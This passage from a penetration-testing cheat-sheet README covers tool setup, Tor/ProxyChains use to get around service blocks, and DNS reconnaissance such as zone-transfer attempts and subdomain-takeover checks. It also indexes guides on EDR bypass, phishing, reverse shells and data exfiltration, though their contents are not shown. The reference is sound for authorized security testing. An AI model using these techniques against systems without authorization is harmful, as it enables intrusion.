# 🦊 Fox Cheat Sheet – Penetration Testing

<h1 align="center">
  <a href="https://github.com/kraloveckey/fox"><img src=".assets/fox.png" width="250" alt="Fox Cheat Sheet – Penetration Testing"></a>
</h1>

> [!IMPORTANT]
> This repository has the collection of awesome penetration testing snippets of codes, commands and other shiny things! It may contain useful tips and tricks. The main purpose is not be a crutch, this is a way to do not waste our precious time!

[`Penetration testing (or PenTesting)`](https://en.wikipedia.org/wiki/Penetration_test) is the practice of launching authorized, simulated attacks against computer systems and their physical infrastructure to expose potential security weaknesses and vulnerabilities. The purpose of this simulated attack is to identify any weak spots in a system’s defenses which attackers could take advantage of. This is like a bank hiring someone to dress as a burglar and try to break into their building and gain access to the vault. If the 'burglar' succeeds and gets into the bank or the vault, the bank will gain valuable information on how they need to tighten their security measures. Should you discover a vulnerability, please follow [this guidance](https://kb.cert.org/vuls/guidance/) to report it responsibly.


> [!TIP]
> 1. [HackTricks](https://book.hacktricks.xyz/) – the wiki where you will find each hacking trick/technique/whatever I have learnt from CTFs, real life apps, reading researches, and news.
> 2. For help with any of the tools write `<tool_name> [-h | -hh | --help]` or `man <tool_name>`.
> 
> 3. Sometimes `-h` can be mistaken for a host or some other option. If that's the case, use `-hh` or `--help` instead, or read the manual with `man`.
>
> 4. Some tools do similar tasks, but get slightly different results. Run everything you can. Many tools complement each other.
> 
> 5. Keep in mind when no protocol nor port number in a URL is specified, i.e., if you specify only `somesite.com`, some tools will default to HTTP protocol and port 80, i.e, to `http://somesite.com:80`.
> 
> 6. Highly recommend doing [Penetration Tester Path](https://academy.hackthebox.com/app/paths/16) and [Web Penetration Tester
Path](https://academy.hackthebox.com/app/paths/17). If you didn't already, read [OWASP Web Security Testing Guide](https://github.com/OWASP/wstg). Checklist can be downloaded [here](https://github.com/OWASP/wstg/tree/master/checklists).
>
> 7. Your contributions and suggestions are heartily♥ welcome. (✿◕‿◕). 

Websites that you should use while writing the report:

* [SysReptor Github](https://github.com/Syslifters/sysreptor) or [SysReptor](https://labs.sysre.pt/)
* [attack.mitre.org](https://attack.mitre.org)
* [cwe.mitre.org/data](https://cwe.mitre.org/data)
* [first.org/cvss/calculator/4.0](https://www.first.org/cvss/calculator/4.0)
* [nvd.nist.gov/ncp/repository](https://nvd.nist.gov/ncp/repository)
* [owasp.org/www-project-top-ten](https://owasp.org/www-project-top-ten)
* [cheatsheetseries.owasp.org](https://cheatsheetseries.owasp.org/Glossary.html)

> [!NOTE]
> The idea for this repository comes from [`penetration-testing-cheat-sheet`](https://github.com/ivan-sincek/penetration-testing-cheat-sheet) project made by Ivan Šincek. If you prefer not to use this version, you can check out the original.

---

## Overview
- [🦊 Fox Cheat Sheet – Penetration Testing](#-fox-cheat-sheet--penetration-testing)
  - [Overview](#overview)
  - [Articles, Playbooks & Deep Dives (70 Guides)](#articles-playbooks--deep-dives)
    - [⚔️ 1. Red Team, C2, Loaders & EDR Internals (22)](./articles/README.md#-1-red-team-c2-loaders--edr-internals)
    - [🏰 2. Active Directory & Enterprise Infrastructure (11)](./articles/README.md#-2-active-directory--enterprise-infrastructure)
    - [🐧 3. Linux Fundamentals, Internals, Networking & Hardening (4)](./articles/README.md#-3-linux-fundamentals-internals-networking--hardening)
    - [🔑 4. Privilege Escalation & Container Breakouts (4)](./articles/README.md#-4-privilege-escalation--container-breakouts)
    - [🔬 5. Reversing, Binary Architecture & Debugging (2)](./articles/README.md#-5-reversing-binary-architecture--debugging)
    - [🌐 6. Modern Web & API Exploitation (18)](./articles/README.md#-6-modern-web--api-exploitation)
    - [📱 7. Mobile Security & Source Code Review (2)](./articles/README.md#-7-mobile-security--source-code-review)
    - [☁️ 8. Cloud, Kubernetes & CI/CD Supply Chain (4)](./articles/README.md#-8-cloud-kubernetes--cicd-supply-chain)
    - [📡 9. Network Protocols, Wireless & Hardware Security (2)](./articles/README.md#-9-network-protocols-wireless--hardware-security)
    - [🧠 10. AI, LLM & Autonomous Agent Security (1)](./articles/README.md#-10-ai-llm--autonomous-agent-security)
  - [Standalone Cheat Sheets & Helper Scripts](#standalone-cheat-sheets--helper-scripts)
- [Fox Tips and Tricks](#fox-tips-and-tricks)
  - [0. Install and Setup Tools](#0-install-and-setup-tools)
    - [API Keys](#api-keys)
    - [User-Agents](#user-agents)
    - [DNS Resolvers](#dns-resolvers)
    - [ProxyChains-NG](#proxychains-ng)
  - [1. Reconnaissance](#1-reconnaissance)
    - [1.1 Useful Websites](#11-useful-websites)
    - [FOCA (Fingerprinting Organizations with Collected Archives)](#foca-fingerprinting-organizations-with-collected-archives)
    - [DNS](#dns)
      - [ASNmap](#asnmap)
      - [dig](#dig)
      - [DNSenum](#dnsenum)
      - [DNSmap](#dnsmap)
      - [DNSRecon](#dnsrecon)
      - [Fierce](#fierce)
      - [host](#host)
      - [nslookup](#nslookup)
      - [Nmap Enumeration](#nmap-enumeration)
      - [WHOIS](#whois)
    - [Amass](#amass)
    - [assetfinder](#assetfinder)
    - [Sublist3r](#sublist3r)
    - [Subfinder](#subfinder)
    - [httpx](#httpx)
    - [gau](#gau)
    - [urlhunter](#urlhunter)
    - [wfuzz](#wfuzz)
    - [Directory Fuzzing](#directory-fuzzing)
      - [dirb](#dirb)
      - [DirBuster](#dirbuster)
      - [Dirsearch](#dirsearch)
      - [feroxbuster](#feroxbuster)
      - [ffuf](#ffuf)
      - [gobuster](#gobuster)
    - [Google Dorks](#google-dorks)
    - [Chad](#chad)
    - [PhoneInfoga](#phoneinfoga)
    - [git-dumper](#git-dumper)
    - [TruffleHog](#trufflehog)
    - [katana](#katana)
    - [Scrapy Scraper](#scrapy-scraper)
    - [snallygaster](#snallygaster)
    - [IIS Tilde Short name Scanning](#iis-tilde-short-name-scanning)
    - [WhatWeb](#whatweb)
    - [Parsero](#parsero)
    - [EyeWitness](#eyewitness)
    - [Wordlists](#wordlists)
  - [2. Scanning/Enumeration](#2-scanningenumeration)
    - [2.1 Useful Websites](#21-useful-websites)
    - [masscan](#masscan)
    - [rustscan](#rustscan)
    - [Nmap](#nmap)
    - [NetExec](#netexec)
    - [NFS](#nfs)
    - [Samba](#samba)
    - [SNMP](#snmp)
    - [testssl.sh](#testsslsh)
    - [OpenSSL](#openssl)
    - [keytool](#keytool)
    - [uncover](#uncover)
    - [Databases](#databases)
      - [MYSQL](#mysql)
      - [MSSQL](#mssql)
      - [PostgreSQL](#postgresql)
      - [sqlite](#sqlite)
    - [Windows OS Enumeration](#windows-os-enumeration)
      - [Windows Basic Commands](#windows-basic-commands)
      - [nbtstat](#nbtstat)
      - [winfo](#winfo)
      - [nbtscan](#nbtscan)
      - [smbclient](#smbclient)
      - [rpcclient](#rpcclient)
      - [enum4linux](#enum4linux)
  - [3. Vulnerability Assessment/Exploiting](#3-vulnerability-assessmentexploiting)
    - [3.1 Useful Websites](#31-useful-websites)
    - [Collaborator Servers](#collaborator-servers)
    - [Subdomain Takeover](#subdomain-takeover)
    - [Search Exploits and Scanners](#search-exploits-and-scanners)
    - [Subzy](#subzy)
    - [subjack](#subjack)
    - [Nikto](#nikto)
    - [WPScan](#wpscan)
    - [Joomla](#joomla)
    - [Nuclei](#nuclei)
    - [Arjun](#arjun)
    - [Insecure Direct Object Reference (IDOR)](#insecure-direct-object-reference-idor)
    - [HTTP Response Splitting](#http-response-splitting)
    - [Cross-Site Scripting (XSS)](#cross-site-scripting-xss)
    - [SQL Injection](#sql-injection)
    - [sqlmap](#sqlmap)
    - [dotdotpwn](#dotdotpwn)
    - [Web Shells](#web-shells)
    - [Send a Payload With Python](#send-a-payload-with-python)
    - [SMTP](#smtp)
  - [4. Post Exploitation](#4-post-exploitation)
    - [4.1 Useful Websites](#41-useful-websites)
    - [Generate a Reverse Shell Payload](#generate-a-reverse-shell-payload)
      - [Generate a Reverse Shell Payload via MSFVenom](#generate-a-reverse-shell-payload-via-msfvenom)
    - [PowerShell Encoded Command](#powershell-encoded-command)
    - [Basics](#basics)
      - [Stabilizing Linux Shell](#stabilizing-linux-shell)
      - [Port Forwarding](#port-forwarding)
        - [SSH Port Forwarding](#ssh-port-forwarding)
        - [sshuttle](#sshuttle)
        - [chisel](#chisel)
        - [socat](#socat)
        - [Netcat Portfwd](#netcat-portfwd)
        - [Meterpreter Portfwd](#meterpreter-portfwd)
        - [ligolo-ng](#ligolo-ng)
      - [Transferring Files Windows](#transferring-files-windows)
      - [Transferring Files Linux](#transferring-files-linux)
    - [Exfiltrating Data](#exfiltrating-data)
      - [Linux Exfiltrating Data](#linux-exfiltrating-data)
      - [SSH Exfiltrating Data](#ssh-exfiltrating-data)
      - [Windows Exfiltrating Data](#windows-exfiltrating-data)
    - [Active Directory and Windows Lateral Movement](#active-directory-and-windows-lateral-movement)
      - [ASREPRoast](#asreproast)
      - [bloodyAD](#bloodyad)
      - [Bloodhound](#bloodhound)
      - [CrackMapExec](#crackmapexec)
      - [DCSync](#dcsync)
      - [dcom-exec](#dcom-exec)
      - [Decode Password](#decode-password)
      - [Evil-WinRM](#evil-winrm)
      - [kerbrute](#kerbrute)
      - [ntpdate](#ntpdate)
      - [powerview](#powerview)
      - [psexec](#psexec)
      - [Rubeus](#rubeus)
      - [RunasCs](#runascs)
      - [smbexec](#smbexec)
      - [wmiexec.py](#wmiexecpy)
    - [Linux Lateral Movement](#linux-lateral-movement)
      - [Linux Search Non-Secure Files](#linux-search-non-secure-files)
      - [Unsafe Bash](#unsafe-bash)
      - [base64](#base64)
        - [Powershell ToBase64String and Linux Base64](#powershell-tobase64string-and-linux-base64)
  - [5. Password Cracking](#5-password-cracking)
    - [5.1 Useful Websites](#51-useful-websites)
    - [crunch](#crunch)
    - [hash-identifier](#hash-identifier)
    - [Hashcat](#hashcat)
    - [Cracking the JWT](#cracking-the-jwt)
    - [Hydra](#hydra)
    - [John the Ripper](#john-the-ripper)
    - [Password Spraying](#password-spraying)
  - [6. Wi-Fi](#6-wi-fi)
    - [Pixie Dust](#pixie-dust)
  - [7. One-Liners for Bug Bounty](#7-one-liners-for-bug-bounty)
  - [8. Miscellaneous](#8-miscellaneous)
    - [8.1 Useful Websites](#81-useful-websites)
    - [cURL](#curl)
    - [Ncat](#ncat)
      - [Port Scanner](#port-scanner)
      - [Send Files](#send-files)
      - [Executing Remote Script](#executing-remote-script)
      - [Chat with Encryption](#chat-with-encryption)
      - [Banner Grabbing](#banner-grabbing)
      - [HTTPS-OpenSSL](#https-openssl)
      - [Catch Shell](#catch-shell)
    - [multi/handler](#multihandler)
    - [ngrok](#ngrok)
    - [Simple Web-Server](#simple-web-server)
    - [SSH](#ssh)
    - [swaks](#swaks)
    - [xfreerdp](#xfreerdp)
    - [Additional References](#additional-references)

---

## Articles, Playbooks & Deep Dives

**[`^        back to top        ^`](#overview)**

> [!TIP]
> Browse all **70 technical guides, Linux manuals, and field notes** in **[`articles/README.md`](./articles/README.md)**.

| Domain | Guides | Key Highlights & Direct Entry Points |
| :--- | :---: | :--- |
| **⚔️ [1. Red Team, C2, Loaders & EDR](./articles/README.md#-1-red-team-c2-loaders--edr-internals)** | `22` | [Red Team Infra](./articles/red-team/red-team-infrastructure-the-full-picture.md) · [Phishing I](./articles/red-team/the-art-of-phishing-part-one.md) & [II](./articles/red-team/the-art-of-phishing-part-two.md) · [Initial Access](./articles/red-team/initial-access-the-art-of-getting-in.md) · [ClickFix & FileFix](./articles/red-team/clickfix-filefix-and-modern-delivery.md) · [Beacons](./articles/red-team/beacon-as-youve-never-seen-it-before.md) · [Shellcode Loaders & Crystal Palace](./articles/red-team/shellcode-loaders-the-art-of-execution.md) · [Persistence](./articles/red-team/persistence-the-art-of-staying-in.md) · [Security Controls](./articles/red-team/sec-controls-the-art-of-breaking-through.md) · [EDR Internals](./articles/red-team/edr-internals-research-and-bypass.md) · [CrowdStrike Falcon](./articles/red-team/inside-the-falcon-how-crowdstrike-catches-you.md) · [Windows WESP](./articles/red-team/wesp-ms-new-way-to-build-edrs.md) · [LSASS](./articles/red-team/lsass-credential-dumping-labs.md) / [Hollowing](./articles/red-team/process-hollowing-and-pe-relocations-lab.md) / [Unhooking Labs](./articles/red-team/ntdll-unhooking-from-disk-lab.md) |
| **🏰 [2. Active Directory & Enterprise](./articles/README.md#-2-active-directory--enterprise-infrastructure)** | `11` | [AD Enumeration & BloodHound](./articles/active-directory/ad-enumeration-and-bloodhound.md) · [Kerberoasting & Timeroasting](./articles/active-directory/kerberos-attacks-and-roasting.md) · [Delegation (RBCD)](./articles/active-directory/kerberos-delegation-playbooks.md) · [ADCS ESC1–ESC17](./articles/active-directory/adcs-certificate-services-esc1-esc17.md) · [Server 2025 dMSA (BadSuccessor) & Shadow Creds](./articles/active-directory/dmsa-badsuccessor-and-modern-credentials.md) · [Coercion & Relaying](./articles/active-directory/coercion-and-ntlm-kerberos-relaying.md) · [SCCM / WSUS](./articles/active-directory/sccm-wsus-mdt-deployment-attacks.md) · [Ligolo-ng Pivoting](./articles/active-directory/network-pivoting-and-ligolo-tunneling.md) |
| **🐧 [3. Linux (Beginner → Advanced)](./articles/README.md#-3-linux-fundamentals-internals-networking--hardening)** | `4` | [Fundamentals, CLI, Permissions, ACLs & SSH](./articles/linux/linux-fundamentals-cli-and-permissions.md) · [Processes, `/proc`, Systemd Sandboxing & Capabilities](./articles/linux/linux-processes-systemd-and-internals.md) · [Networking (`iproute2`, `ss`, `tcpdump`, `nftables`)](./articles/linux/linux-networking-firewalls-and-diagnostics.md) · [Kernel Security (`Namespaces`, `eBPF`, `PAM`, `AppArmor`/`SELinux`, `auditd`)](./articles/linux/linux-security-auditing-kernel-and-mac.md) |
| **🔑 [4. Privilege Escalation & Breakout](./articles/README.md#-4-privilege-escalation--container-breakouts)** | `4` | [Windows Privilege Escalation](./articles/privilege-escalation/windows-privilege-escalation.md) · [Linux Privilege Escalation](./articles/privilege-escalation/linux-privilege-escalation.md) · [Docker & Container Escape](./articles/privilege-escalation/docker-and-container-escape.md) · [Restricted Shell Breakouts](./articles/privilege-escalation/restricted-shells-and-breakout.md) |
| **🔬 [5. Reversing & Binary Debugging](./articles/README.md#-5-reversing-binary-architecture--debugging)** | `2` | [Linux ELF64 Internals, x86-64 ABI, Mitigations & GDB](./articles/reversing/elf-x64-architecture-and-gdb-debugging.md) · [Windows PE32+ Anatomy, PEB/TEB, Kernel Call Path & WinDbg](./articles/reversing/windows-pe-internals-and-windbg-architecture.md) |
| **🌐 [6. Modern Web & API Exploitation](./articles/README.md#-6-modern-web--api-exploitation)** | `18` | [JWT](./articles/web-api/jwt-json-web-token-attacks.md) · [OAuth & SAML](./articles/web-api/oauth-and-saml-attacks.md) · [GraphQL](./articles/web-api/graphql-injection.md) · [HTTP Request Smuggling](./articles/web-api/http-request-smuggling.md) · [Race Conditions](./articles/web-api/race-conditions.md) · [Prototype Pollution](./articles/web-api/prototype-pollution.md) · [CSPT & ORM Leaks](./articles/web-api/client-side-path-traversal-and-orm-leak.md) · [SSRF & IMDS](./articles/web-api/ssrf-and-cloud-metadata.md) · [SSTI](./articles/web-api/ssti-server-side-template-injection.md) · [XXE](./articles/web-api/xxe-xml-external-entity.md) · [Deserialization](./articles/web-api/insecure-deserialization.md) · [SQLi](./articles/web-api/sql-injection-playbook.md) · [File Upload & LFI](./articles/web-api/file-upload-and-lfi-traversal.md) |
| **📱 [7. Mobile & Source Code Review](./articles/README.md#-7-mobile-security--source-code-review)** | `2` | [Android & iOS Security Architecture & Auditing (OWASP MASVS)](./articles/mobile/android-and-ios-security-assessment.md) · [Secure Source Code Review Methodology & Multi-Language Sink Hunting](./articles/mobile/secure-source-code-review-methodology.md) |
| **☁️ [8. Cloud, Kubernetes & CI/CD](./articles/README.md#-8-cloud-kubernetes--cicd-supply-chain)** | `4` | [AWS Pentesting Playbook](./articles/cloud-cicd/aws-pentesting-playbook.md) · [Azure & Entra ID Playbook](./articles/cloud-cicd/azure-and-entra-id-playbook.md) · [Kubernetes Pentesting](./articles/cloud-cicd/kubernetes-pentesting.md) · [CI/CD Pipelines (GitHub Actions / GitLab) & Secrets](./articles/cloud-cicd/cicd-pipelines-and-secrets.md) |
| **📡 [9. Network, Wireless & Hardware](./articles/README.md#-9-network-protocols-wireless--hardware-security)** | `2` | [Enterprise Network Protocols (`SMB`, `NFS`, `SNMP`, `LDAPS`, `DNS`, `TLS`)](./articles/network-wireless/enterprise-network-protocols-security-and-auditing.md) · [Wireless (`WPA3-SAE`, `802.1X`, `BLE`, `RFID`) & Hardware/Boot (`TPM 2.0`, `LUKS2`, `BitLocker`)](./articles/network-wireless/wireless-wpa3-ble-rfid-and-hardware-security.md) |
| **🧠 [10. AI, LLM & Agent Security](./articles/README.md#-10-ai-llm--autonomous-agent-security)** | `1` | [AI, LLM & Autonomous Agent Pentesting: Prompt Injection, RAG & Tool Hijacking](./articles/ai-llm/llm-prompt-injection-and-agent-attacks.md) |

### Standalone Cheat Sheets & Helper Scripts

* **[`msfvenom-payloads.md`](./msfvenom-payloads.md)** – Quick-copy `msfvenom` reverse/bind shell payloads for Linux, Windows, PHP, Java, DLL, MSI, and Base64.
* **[`openvpn3-connect-kali-linux.md`](./openvpn3-connect-kali-linux.md)** – Installing and managing persistent `openvpn3` client sessions on Kali Linux.
* **[`scripts/param_pollution.py`](./scripts/param_pollution.py)** – Python generator for HTTP Parameter Pollution (query-string & JSON) and IDOR fuzzing payloads.

---

# Fox Tips and Tricks

<h4 align="center">Hello there! Don't miss out – let's check it out now 🦊</h4>

<h4 align="center">
  <a href="https://github.com/kraloveckey/fox"><img src=".assets/boogeyman.png" width="250" height="250" alt="Fox Cheat Sheet – Penetration Testing"></a> <br> <br> <p align="center"> » <b><code><a href="https://github.com/kraloveckey/fox/issues">All suggestions are welcome</a></code></b> « <br><br></p>
</h4>

---

## 0. Install and Setup Tools

**[`^        back to top        ^`](#overview)**

Most tools can be installed with the Linux package manager:

```shell
apt update && apt -y install sometool
```

For more information see [kali.org/tools](https://www.kali.org/tools).

---

Some Python tools need to be downloaded and installed manually:

```shell
python3 setup.py install
```

Or, installed from the [pipx](https://pipx.pypa.io/):

```shell
# https://github.com/pypa/pipx

python3 -m pip install --user pipx
python3 -m pipx ensurepath

# Install an application globally:
pipx install pycowsay
pycowsay mooo

# Run an application without installing:
pipx run pycowsay moo
```

---

Some Golang tools need to be downloaded and built manually:

```shell
go build sometool.go
```

Or, installed directly:

```shell
go install -v github.com/user/sometool@latest
```

For more information see [pkg.go.dev](https://pkg.go.dev).

To set up Golang, run:

```shell
apt -y install golang

echo "export GOROOT=/usr/lib/go" >> ~/.zshrc
echo "export GOPATH=$HOME/go" >> ~/.zshrc
echo "export PATH=$GOPATH/bin:$GOROOT/bin:$PATH" >> ~/.zshrc

source ~/.zshrc
```

If you use other console, you might need to write to `~/.bashrc`, etc.

---

Some tools, that are in the form of binaries or shell scripts, can be moved to `/usr/bin/` directory for the ease of use:

```shell
mv sometool.sh /usr/bin/sometool && chmod +x /usr/bin/sometool
```

---

Some Java tools need to be downloaded and ran manually with Java (JRE):

```shell
java -jar sometool.jar
```

---

### API Keys

**[`^        back to top        ^`](#overview)**

List of useful APIs to integrate in your tools:

* [shodan.io](https://developer.shodan.io) – IoT search engine and more.
* [censys.io](https://search.censys.io/api) – domain lookup and more.
* [github.com](https://github.com/settings/tokens) – public source code repository lookup.
* [virustotal.com](https://developers.virustotal.com/reference/overview) – malware database lookup.
* [cloud.projectdiscovery.io](https://cloud.projectdiscovery.io) – ProjectDiscovery tools

---

### User-Agents

**[`^        back to top        ^`](#overview)**

Download a list of bot-safe User-Agents, requires [scrapeops.io](https://scrapeops.io) API key:

```shell
python3 -c 'import json, requests; open("./user_agents.txt", "w").write(("\n").join(requests.get("http://headers.scrapeops.io/v1/user-agents?api_key=SCRAPEOPS_API_KEY&num_results=100", verify = False).json()["result"]))'
```

---

### DNS Resolvers

**[`^        back to top        ^`](#overview)**

Download a list of trusted DNS resolvers, or manually from [trickest/resolvers](https://github.com/trickest/resolvers):

```shell
python3 -c 'import json, requests; open("./resolvers.txt", "w").write(requests.get("https://raw.githubusercontent.com/trickest/resolvers/main/resolvers-trusted.txt", verify = False).text)'
```

---

### ProxyChains-NG

**[`^        back to top        ^`](#overview)**

If Google or any other search engine or service blocks your tool, use ProxyChains-NG and Tor to bypass the restriction.

Installation:

```shell
apt update && apt -y install proxychains4 tor torbrowser-launcher
```

Do the following changes in `/etc/proxychains4.conf`:

```shell
round_robin
chain_len = 1
proxy_dns
remote_dns_subnet 224
tcp_read_time_out 15000
tcp_connect_time_out 8000
[ProxyList]
socks5 127.0.0.1 9050
```

Make sure to comment any chain type other than `round_robin` – e.g., comment `strict_chain` into `# strict_chain`.

Start Tor:

```shell
service tor start
```

Then, run any tool you want:

```shell
proxychains4 sometool
```

Using only Tor most likely won't be enough, you will need to add more proxies \([1](https://geonode.com/free-proxy-list)\)\([2](https://proxyscrape.com/home)\) to `/etc/proxychains4.conf`; however, it is hard to find free and stable proxies that are not already blacklisted.

Download a list of free proxies:

```shell
curl -s 'https://proxylist.geonode.com/api/proxy-list?limit=50&page=1&sort_by=lastChecked&sort_type=desc' -H 'Referer: https://proxylist.geonode.com/' | jq -r '.data[] | "\(.protocols[]) \(.ip) \(.port)"' > proxychains.txt

curl -s 'https://proxylist.geonode.com/api/proxy-list?limit=50&page=1&sort_by=lastChecked&sort_type=desc' -H 'Referer: https://proxylist.geonode.com/' | jq -r '.data[] | "\(.protocols[])://\(.ip):\(.port)"' > proxies.txt
```

---

## 1. Reconnaissance

**[`^        back to top        ^`](#overview)**

> [!TIP]
> 1. Keep in mind that some legacy websites might only be accessible through specific web browsers such as MS Internet Explorer or MS Edge.
>
> 2. Keep in mind that some websites may be missing the index page and may not redirect you to the real home page. If that's the case, try to manually guess a full path to the home page, use [wayback machine](https://archive.org) or [gau](#gau) to find old URLs, or try directory fuzzing with [feroxbuster](#feroxbuster) or [DirBuster](#dirbuster).
>
> 3. Search the Internet for default / pre-defined paths and files for a specific web application. Use the gathered information in combination with [Google Dorks](#google-dorks), [Chad](#chad), and [httpx](#httpx) to find the same paths and files on different subdomains. For not so common web applications, try to find and browse the source code for default / pre-defined paths and files.
> 
> 4. You can find the application's source code on [GitHub](https://github.com), [GitLab](https://gitlab.com), [Bitbucket](https://bitbucket.org), [searchcode](https://searchcode.com), etc.
>
> 5. Search the application's source code for hardcoded sensitive information with [TruffleHog](#trufflehog). Don't forget to check old GitHub commits for old but still active API keys or credentials.
>
> 6. Inspect the web console for possible errors. Inspect the application's source code for possible comments.
>
> 7. Don't forget to access the web server over an IP address because you might find server's default welcome page or some other content.
>
> 8. Read what is [ASN](https://www.arin.net/resources/guide/asn) and [CIDR](https://aws.amazon.com/what-is/cidr) before starting your OSINT.

---

### 1.1 Useful Websites

**[`^        back to top        ^`](#overview)**

**Domain, IP & Network Reconnaissance**
* [whois.domaintools.com](https://whois.domaintools.com) – domain WHOIS lookup.
* [dnsdumpster.com](https://dnsdumpster.com/) – DNS recon and research.
* [network-tools.com](https://network-tools.com/nslook/) – network troubleshooting tools.
* [dnsqueries.com](https://www.dnsqueries.com/en/) – DNS diagnostic tools.
* [mxtoolbox.com](https://mxtoolbox.com/) – DNS, SMTP, and blacklist checks.
* [otx.alienvault.com](https://otx.alienvault.com) – domain lookup.
* [reverseip.domaintools.com](https://reverseip.domaintools.com) – web-based reverse IP lookup.
* [lookup.icann.org](https://lookup.icann.org) – ICANN registration data lookup.
* [sitereport.netcraft.com](https://sitereport.netcraft.com) – website infrastructure profiling.
* [searchdns.netcraft.com](https://searchdns.netcraft.com) – web-based DNS lookup.
* [search.censys.io](https://search.censys.io) – domain lookup and more.
* [crt.sh](https://crt.sh) – certificate fingerprinting.
* [radar.cloudflare.com](https://radar.cloudflare.com) – website lookup and more.
* [dnschecker.org](https://dnschecker.org/) – global DNS propagation check.
* [haveibeensquatted.com](https://haveibeensquatted.com/) – check for typosquatting domains.
* [ifconfig.io](https://ifconfig.io/) – network info.
* [abuseipdb.com](https://www.abuseipdb.com/) – check IP reputation and threat intelligence.
* [ipvoid.com](https://www.ipvoid.com/) – IP blacklists and tools.
* [myip.ms](https://myip.ms/) – IP address information.
* [search.arin.net](https://search.arin.net/) – ARIN IP/ASN search.
* [macaddress.io](https://macaddress.io/) – MAC address vendor lookup.
* [iknowwhatyoudownload.com](https://iknowwhatyoudownload.com/en/peer/) – discover torrent downloads by IP.
* [opencellid.org](https://opencellid.org/) – cell tower locations for OSINT.

**OSINT Frameworks & Search**
* [commoncrawl.org](https://commoncrawl.org/get-started) – web crawl dumps.
* [searchcode.com](https://searchcode.com) – source code search engine.
* [archive.org](https://archive.org) – wayback machine.
* [shodan.io](https://www.shodan.io) – IoT search engine.
* [whoisds.com](https://www.whoisds.com/newly-registered-domains) – newly registered domains.
* [osintframework.com](https://osintframework.com/) – huge collection of OSINT tools.
* [nitinpandey.in/ihunt](https://nitinpandey.in/ihunt/) – complete OSINT framework.
* [abhijithb200.github.io/investigator](https://abhijithb200.github.io/investigator/) – OSINT tools aggregator.
* [cybersec.org/search/index.php](https://cybersec.org/search/index.php) – specialized cybersecurity search engine.
* [extract.pics](https://extract.pics/) – extract images from websites.

**People, Accounts & Breaches**
* [haveibeenpwned.com](https://haveibeenpwned.com) – check if email/phone was compromised in a breach.
* [haveibeenpwned.com/Passwords](https://haveibeenpwned.com/Passwords) – Pwned passwords lookup.
* [intelx.io](https://intelx.io) – database breaches.
* [search.wikileaks.org](https://search.wikileaks.org) – WikiLeaks document search.
* [pgp.circl.lu](https://pgp.circl.lu) – OpenPGP key server.
* [sherlockeye.io](https://sherlockeye.io) – account lookup.
* [whatsmyname.app](https://whatsmyname.app/) – username enumeration across sites.
* [usersearch.ai](https://usersearch.ai/) – username OSINT.
* [sec.hpi.de/ilc/](https://sec.hpi.de/ilc/?) – identity leak checker.
* [bugmenot.com](http://bugmenot.com/) – bypass forced logins with shared accounts.

**Malware Analysis & Threat Intel (Sandboxes)**
* [opendata.rapid7.com](https://opendata.rapid7.com) – scan dumps.
* [virustotal.com](https://www.virustotal.com/gui/home/search) – malware database lookup.
* [virusscan.jotti.org](https://virusscan.jotti.org/en-US/scan-file) – free online malware scanner.
* [filescan.io](https://www.filescan.io/scan) – next-gen malware analysis platform.
* [virscan.org](https://www.virscan.org/) – multi-engine file scanner.
* [docguard.io](https://www.docguard.io/) – document malware analysis.
* [tria.ge](https://tria.ge/login) – malware analysis sandbox.
* [filesec.io](https://filesec.io/) – latest file extension security intel.
* [threatfox.abuse.ch](https://threatfox.abuse.ch/browse/) – share and search indicators of compromise (IOCs).
* [urlscan.io](https://urlscan.io/) – sandbox for URLs.
* [url2png.com](https://www.url2png.com/) – secure website screenshots.
* [phishtank.org](https://phishtank.org/) – phishing URL database.

---

**[`^        back to top        ^`](#overview)**

### FOCA (Fingerprinting Organizations with Collected Archives)

[`FOCA (Fingerprinting Organizations with Collected Archives)`](https://github.com/ElevenPaths/FOCA) – Find metadata and hidden information in files.

Minimum requirements:

* Microsoft Windows (64 bits). Versions 7, 8, 8.1 and 10.
* Download and install [MS SQL Server 2014 Express](https://www.microsoft.com/en-us/download/details.aspx?id=42299) or greater.
* Download and install [MS .NET Framework 4.7.1 Runtime](https://dotnet.microsoft.com/download/dotnet-framework/net471) or greater.
* Download and install [MS Visual C++ 2010 (64-bit)](https://www.microsoft.com/en-us/download/developer-tools.aspx) or greater.
* Download and install [FOCA](https://github.com/ElevenPaths/FOCA/releases).

GUI is very intuitive.

---

### DNS

**[`^        back to top        ^`](#overview)**

#### ASNmap

**[`^        back to top        ^`](#overview)**

Installation:

```shell
go install -v github.com/projectdiscovery/asnmap/cmd/asnmap@latest
```

Get the ProjectDiscovery API key from [cloud.projectdiscovery.io](https://cloud.projectdiscovery.io) and run:

```shell
asnmap -auth
```

Fetch ASN for IP:

```shell
asnmap --silent -r resolvers.txt -i ip | tee -a asnmap_asn_results.txt
```

Fetch CIDRs for ASN:

```shell
asnmap --silent -r resolvers.txt -a asn | tee -a asnmap_cidr_results.txt
```

**If ASN belongs to a cloud provider, you will get a lot of CIDRs / IPs, which might not be all within your scope!**

Fetch CIDRs for organization ID:

```shell
asnmap --silent -r resolvers.txt -org id | tee -a asnmap_cidr_results.txt
```

---

#### dig

**[`^        back to top        ^`](#overview)**

Fetch name servers:

```shell
dig +noall +answer -t NS somedomain.com
```

Fetch mail exchange servers:

```shell
dig +noall +answer -t MX somedomain.com
```

Interrogate a name server:

```shell
dig +noall +answer -t ANY somedomain.com @ns.somedomain.com
dig any DOMAIN @IP_OR_DOMAIN
```

Fetch the zone file from a name server:

```shell
dig +noall +answer -t AXFR somedomain.com @ns.somedomain.com
dig axfr DOMAIN @IP_OR_DOMAIN
```

After that test nameservers:

`host -l < domain > < nameserver >`

```shell
host -l domain.com ns2.domain.com
```

Reverse IP lookup:

```shell
dig +noall +answer -x 192.168.8.5
```

Subdomain Takeover Check if subdomains are dead, look for `NXDOMAIN`, `SERVFAIL`, or `REFUSED` status codes:

```shell
for subdomain in $(cat subdomains.txt); do res=$(dig "${subdomain}" -t A +noall +comments +timeout=3 | grep -Po '(?<=status\:\ )[^\s]+(?<!\,)'); echo "${subdomain} | ${res}"; done | sort -uf | tee -a subdomains_to_status.txt

grep -v 'NOERROR' subdomains_to_status.txt | grep -Po '[^\s]+(?=\ \|)' | sort -uf | tee -a subdomains_errors.txt

grep 'NOERROR' subdomains_to_status.txt | grep -Po '[^\s]+(?=\ \|)' | sort -uf | tee subdomains.txt # overwrite
```

See how to gather canonical names (CNAMEs) for the dead subdomains with [host](#host).

---

#### DNSenum

**[`^        back to top        ^`](#overview)**

```shell
dnsenum targetdomain.com
```

```shell
dnsenum --target_domain_subs.txt -v -f dns.txt -u a -r targetdomain.com
```

---

#### DNSmap

